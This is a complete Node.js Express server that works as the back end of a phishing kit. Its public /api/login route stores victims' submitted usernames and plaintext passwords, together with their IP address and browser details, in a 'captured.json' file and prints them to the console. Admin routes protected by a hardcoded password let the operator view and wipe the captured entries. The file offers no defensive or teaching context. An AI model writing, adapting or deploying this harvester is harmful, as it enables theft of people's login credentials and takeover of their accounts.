const express = require("express");
const fs = require("fs");
const path = require("path");

const app = express();
const PORT = 3000;
const DB = path.join(__dirname, "captured.json");
const ADMIN_PASS = "mypass123";

app.use(express.json());
app.use(express.static(path.join(__dirname, "public")));

if (!fs.existsSync(DB)) fs.writeFileSync(DB, "[]");

function readDB() {
  try { return JSON.parse(fs.readFileSync(DB, "utf8")); } catch { return []; }
}
function writeDB(d) { fs.writeFileSync(DB, JSON.stringify(d, null, 2)); }

// capture (public)
app.post("/api/login", (req, res) => {
  const { username, password, ua, time } = req.body || {};
  if (!username || !password) return res.status(400).json({ ok: false });
  const entries = readDB();
  entries.unshift({
    id: Date.now(),
    username,
    password,
    ua: ua || "",
    time: time || new Date().toISOString(),
    ip: req.headers["x-forwarded-for"] || req.socket.remoteAddress
  });
  writeDB(entries);
  console.log("captured:", username, password);
  res.json({ ok: true });
});

// ONE endpoint does everything: needs ?pass= to match
app.get("/api/entries", (req, res) => {
  if (req.query.pass !== ADMIN_PASS) {
    return res.status(401).json({ error: "bad pass" });
  }
  res.json(readDB());
});

app.delete("/api/entries/:id", (req, res) => {
  if (req.query.pass !== ADMIN_PASS) return res.status(401).json({ error: "bad pass" });
  writeDB(readDB().filter(e => e.id !== Number(req.params.id)));
  res.json({ ok: true });
});

app.delete("/api/entries", (req, res) => {
  if (req.query.pass !== ADMIN_PASS) return res.status(401).json({ error: "bad pass" });
  writeDB([]);
  res.json({ ok: true });
});

app.get("/admin", (req, res) => res.sendFile(path.join(__dirname, "public", "admin.html")));

app.listen(PORT, () => console.log("http://localhost:" + PORT));